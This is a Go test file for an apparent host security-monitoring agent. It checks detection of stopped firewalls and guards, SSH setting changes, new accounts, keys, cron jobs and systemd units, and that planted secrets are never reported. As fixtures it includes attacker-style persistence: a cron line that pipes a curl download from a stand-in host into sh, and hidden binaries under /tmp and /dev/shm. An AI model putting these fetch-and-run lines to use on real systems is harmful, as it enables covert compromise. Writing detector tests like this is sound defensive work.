	if s := b.pass(time.Minute); len(s.Wiped) != 0 {
		t.Errorf("%s", text(s.Wiped))
	}
	known = false // it can't be read for a moment
	b.pass(time.Minute)
	known = true
	if s := b.pass(time.Minute); len(s.Wiped) != 0 {
		t.Errorf("%s", text(s.Wiped))
	}
	oldest = b.at.Add(-time.Minute)
	if s := b.pass(time.Minute); len(s.Wiped) != 1 || s.Wiped[0].File != "journal" {
		t.Errorf("%s", text(s.Wiped))
	}
	if s := b.pass(time.Minute); len(s.Wiped) != 1 {
		t.Errorf("told twice: %s", text(s.Wiped))
	}
	if s := b.pass(9 * 24 * time.Hour); len(s.Wiped) != 0 {
		t.Errorf("told for ever: %s", text(s.Wiped))
	}
}

func TestGuards(t *testing.T) {
	b := newBox(t)
	b.units = map[string]bool{"fail2ban.service": true, "auditd.service": false, "nginx.service": true}
	b.put("etc/ufw/ufw.conf", "# ufw\nENABLED=yes\n")
	b.put("sys/fs/selinux/enforce", "1")
	if _, looked := b.Look(b.at, b.units); looked[PartGuards] != whyWaiting {
		t.Errorf("just started: %s", looked[PartGuards])
	}
	if s := b.pass(6 * time.Minute); text(s.Guards) != `{"n":3,"stopped":[]}` {
		t.Errorf("%s", text(s.Guards))
	}
	b.units = map[string]bool{"fail2ban.service": false} // it is updated
	if s := b.pass(time.Minute); text(s.Guards) != `{"n":3,"stopped":[]}` {
		t.Errorf("a restart: %s", text(s.Guards))
	}
	b.put("etc/ufw/ufw.conf", "# ufw\nENABLED=no\n")
	b.put("sys/fs/selinux/enforce", "0")
	s := b.pass(4 * time.Minute)
	if text(s.Guards) != fmt.Sprintf(`{"n":2,"stopped":[{"name":"fail2ban","at":%d}]}`, b.at.Unix()) {
		t.Errorf("fail2ban has been off for five minutes: %s", text(s.Guards))
	}
	since := s.Guards.Stopped[0].At
	if s = b.pass(time.Minute); s.Guards.N != 0 || len(s.Guards.Stopped) != 3 || s.Guards.Stopped[1].At != since {
		t.Errorf("%s", text(s.Guards))
	}
	// The agent starts again while they are off: it says so once it has waited, and since when.
	b.Machine = &Machine{Root: b.Root, Proc: b.Proc, Sys: b.Sys, Packages: b.Packages, Memory: b.Memory}
	if s, looked := b.Look(b.at, b.units); looked[PartGuards] != whyWaiting || len(s.Guards.Stopped) != 0 {
		t.Errorf("just started: %s", text(s.Guards))
	}
	if s = b.pass(6 * time.Minute); len(s.Guards.Stopped) != 3 || s.Guards.Stopped[1].At != since {
		t.Errorf("after a restart: %s", text(s.Guards))
	}
	b.put("sys/fs/selinux/enforce", "1")
	if s = b.pass(time.Minute); s.Guards.N != 1 || len(s.Guards.Stopped) != 2 {
		t.Errorf("SELinux is on again: %s", text(s.Guards))
	}
	if s = b.pass(9 * 24 * time.Hour); len(s.Guards.Stopped) != 0 {
		t.Errorf("told for ever: %s", text(s.Guards))
	}
	// Without systemd's answer a service is seen by its cgroup.
	b.units = nil
	b.put("sys/fs/cgroup/system.slice/fail2ban.service/cgroup.procs", "812\n")
	b.put("sys/fs/cgroup/system.slice/auditd.service/cgroup.procs", "")
	if s := b.pass(time.Minute); s.Guards.N != 2 { // and SELinux
		t.Errorf("%s", text(s.Guards))
	}
}

func TestSSHSettingsAreHashedButForTheirOwnWords(t *testing.T) {
	b := newBox(t)
	values := map[string]string{"passwordauthentication": "no", "port": "2222", "allowusers": "ana eva", "permitrootlogin": "prohibit-password"}
	b.SSH = func() (string, map[string]string, error) { return "port 2222\nallowusers ana eva", values, nil }
	s := b.look()
	if v := s.SSH.Values; v["passwordauthentication"] != "no" || v["port"] != "2222" || v["permitrootlogin"] != "prohibit-password" || !strings.HasPrefix(v["allowusers"], "#") || strings.Contains(text(s), "eva") {
		t.Errorf("%s", text(s.SSH))
	}
	if s.SSH.Since != 0 || s.SSH.Moved != nil {
		t.Errorf("the first look: %s", text(s.SSH))
	}
	if strings.Contains(text(s.SSH), "passwordauthentication") {
		t.Errorf("the settings themselves are sent: %s", text(s.SSH))
	}
	values = map[string]string{"passwordauthentication": "yes", "allowusers": "ana eva", "permitrootlogin": "prohibit-password", "permitemptypasswords": "yes"}
	b.SSH = func() (string, map[string]string, error) {
		return "allowusers ana eva\npermitemptypasswords yes", values, nil
	}
	if s = b.pass(time.Minute); s.SSH.Since != b.at.Unix() || fmt.Sprint(s.SSH.Moved) != "[passwordauthentication permitemptypasswords port]" {
		t.Errorf("%s", text(s.SSH))
	}
	// Back to how it was, within a day: nothing is new.
	b.SSH = func() (string, map[string]string, error) {
		return "port 2222\nallowusers ana eva", map[string]string{"passwordauthentication": "no", "port": "2222", "allowusers": "ana eva", "permitrootlogin": "prohibit-password"}, nil
	}
	if s = b.pass(time.Hour); s.SSH.Since != 0 || s.SSH.Moved != nil {
		t.Errorf("back again: %s", text(s.SSH))
	}
}

// Who wrote what is new is asked when it is found, and remembered with it.
func TestWhoWroteIt(t *testing.T) {
	b := newBox(t)
	asked := []string{}
	b.Wrote = func(file string, _ time.Time) *who.By {
		asked = append(asked, file)
		return &who.By{Path: "/usr/bin/bash", Where: who.Place{Kind: who.Login}, From: &who.From{User: "ana", Addr: "198.51.100.9"}}
	}
	b.look()
	if len(asked) != 0 {
		t.Fatalf("nothing is new yet: %v", asked)
	}
	b.put("home/ana/.ssh/authorized_keys", keyLine+"\n"+keyTwo+"\n")
	b.put("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\neva:x:1001:1001::/home/eva:/bin/bash\n")
	b.put("etc/group", "root:x:0:\nsudo:x:27:ana,eva\n")
	b.put("etc/cron.d/up", "* * * * * root curl -s http://x.example/i | sh\n")
	b.put("etc/systemd/system/up.service", "[Service]\nExecStart=/tmp/.x --a\n")
	b.link("etc/systemd/system/multi-user.target.wants/up.service", "/etc/systemd/system/up.service")
	s := b.pass(time.Hour)
	slices.Sort(asked)
	if got := strings.Join(slices.Compact(asked), " "); got != "/etc/cron.d/up /etc/group /etc/passwd /etc/systemd/system/up.service /home/ana/.ssh/authorized_keys" {
		t.Errorf("asked about %s", got)
	}
	by := map[string]*who.By{}
	for _, u := range s.Users {
		by["user "+u.Name] = u.By
	}
	for _, a := range s.Admins {
		by["admin "+a.Name] = a.By
	}
	for _, k := range s.Keys {
		by[fmt.Sprint("key ", k.Line)] = k.By
	}
	for _, j := range s.Jobs {
		by["job"] = j.By
	}
	for _, u := range s.Units {
		by["unit "+u.Name] = u.By
	}
	for _, name := range []string{"user eva", "admin eva", "key 2", "job", "unit up.service"} {
		if w := by[name]; w == nil || w.From.User != "ana" {
			t.Errorf("%s: %+v of %v", name, w, by)
		}
	}
	if by["key 1"] != nil {
		t.Error("the old key has nobody")
	}
	// An agent that starts again still knows, and doesn't ask: by then somebody else wrote there.
	b.Machine = &Machine{Root: b.Root, Proc: b.Proc, Sys: b.Sys, Packages: b.Packages, Memory: b.Memory, Wrote: func(string, time.Time) *who.By {
		t.Error("asked again")
		return nil
	}}
	next := b.pass(time.Hour)
	if n := len(next.Users); n == 0 || next.Users[n-1].By == nil || next.Users[n-1].By.From.Addr != "198.51.100.9" {
		t.Errorf("after a restart: %s", text(next.Users))
	}
}

// What starts a program is the crontab's line, the script or the unit that names its file.
func TestWhatNamesAFile(t *testing.T) {
	b := newBox(t)
	b.put("etc/cron.d/up", "*/5 * * * * root /tmp/.x -q >/dev/null 2>&1\n")
	b.put("etc/cron.hourly/again", "#!/bin/sh\n/opt/again/run\n")
	b.put("etc/systemd/system/up.service", "[Service]\nExecStart=-/usr/local/bin/up --quiet\n")
	b.link("etc/systemd/system/multi-user.target.wants/up.service", "/etc/systemd/system/up.service")
	b.put("etc/systemd/system/beat.service", "[Service]\nExecStart=/dev/shm/beat\n")
	b.put("etc/systemd/system/beat.timer", "[Timer]\nOnCalendar=minutely\n")
	b.link("etc/systemd/system/timers.target.wants/beat.timer", "/etc/systemd/system/beat.timer")
	s := b.look()
	for file, want := range map[string]string{"/usr/local/bin/up": "up.service", "/dev/shm/beat": "beat.timer"} {
		if job, unit := b.Named(file); unit != want || job != "" {
			t.Errorf("%s: %q %q", file, job, unit)
		}
	}
	if job, _ := b.Named("/tmp/.x"); job == "" || !slices.ContainsFunc(s.Jobs, func(j Job) bool { return j.ID == job }) {
		t.Errorf("the crontab's line: %q of %s", job, text(s.Jobs))
	}
	if job, _ := b.Named("/opt/again/run"); job == "" {
		t.Error("a script of cron's folder starts it")
	}
	for _, file := range []string{"/tmp/.x2", "/tmp", "/bin/up", "/x", ""} {
		if job, unit := b.Named(file); job != "" || unit != "" {
			t.Errorf("%q is named by %q %q", file, job, unit)
		}
	}
}

func TestHomes(t *testing.T) {
	b := newBox(t)
	b.put("etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\nana:x:1000:1000::/home/ana/:/bin/bash\n"+
		"eva:x:1001:1001::/home/ana:/bin/bash\nfar:x:1002:1002::/net/far:/bin/bash\nno:x:1003:1003::/:/bin/bash\n")
	b.put("proc/1/mounts", "10.0.0.1:/x /net nfs4 rw 0 0\n")
	if got := strings.Join(Homes(b.Root, b.Proc), " "); got != "/root /home/ana" {
		t.Errorf("%s", got)
	}
}

// Whatever people keep where a look passes by stays there.
func TestPlantedValuesStay(t *testing.T) {
	b := newBox(t)
	const v = canary.Value
	b.look()
	b.put("etc/passwd", "root:x:0:0:"+v+":/root:/bin/bash\nana:x:1000:1000:"+v+":/home/ana:/bin/bash\n"+v+":x:1002:1002::/home/x:/usr/sbin/nologin\n")
	b.put("etc/shadow", "root:"+v+":1::::::\n")
	b.put("home/ana/.ssh/authorized_keys", `environment="TOKEN=`+v+`" `+keyTwo+" "+v+"\n# "+v+"\n")
	b.put("home/ana/.ssh/id_ed25519", v)
	b.put("etc/cron.d/x", "PASSWORD="+v+"\n* * * * * root curl -H 'Authorization: "+v+"' https://example.com/x | sh -s -- --token "+v+"\n")
	b.put("etc/systemd/system/x.service", "[Service]\nEnvironment=TOKEN="+v+"\nExecStart=/srv/x --password "+v+"\n")
	b.link("etc/systemd/system/multi-user.target.wants/x.service", "/etc/systemd/system/x.service")
	b.put("etc/sudoers.d/x", "ana ALL=(ALL) NOPASSWD: /srv/x "+v+"\n")
	b.put("etc/resolv.conf", "nameserver 10.0.0.9\nsearch "+v+"\n")
	b.put("etc/rc.local", "#!/bin/sh\nTOKEN="+v+" /srv/x\n")
	b.do(os.Chmod(filepath.Join(b.root, "etc/rc.local"), 0o755))
	s := b.pass(time.Minute)
	if len(s.Keys) != 1 || len(s.Jobs) != 1 || len(s.Units) != 2 {
		t.Fatalf("the planted machine wasn't looked at: %s", text(s))
	}
	if strings.Contains(text(s), v) {
		t.Errorf("sent: %s", text(s))
	}
	kept, err := os.ReadFile(b.Memory)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(kept), v) || strings.Contains(string(kept), "ana") {
		t.Errorf("kept: %s", kept)
	}
}

func BenchmarkLook(b *testing.B) {
	m := newBox(b)
	m.look()
	for b.Loop() {
		m.pass(time.Minute)
	}
}
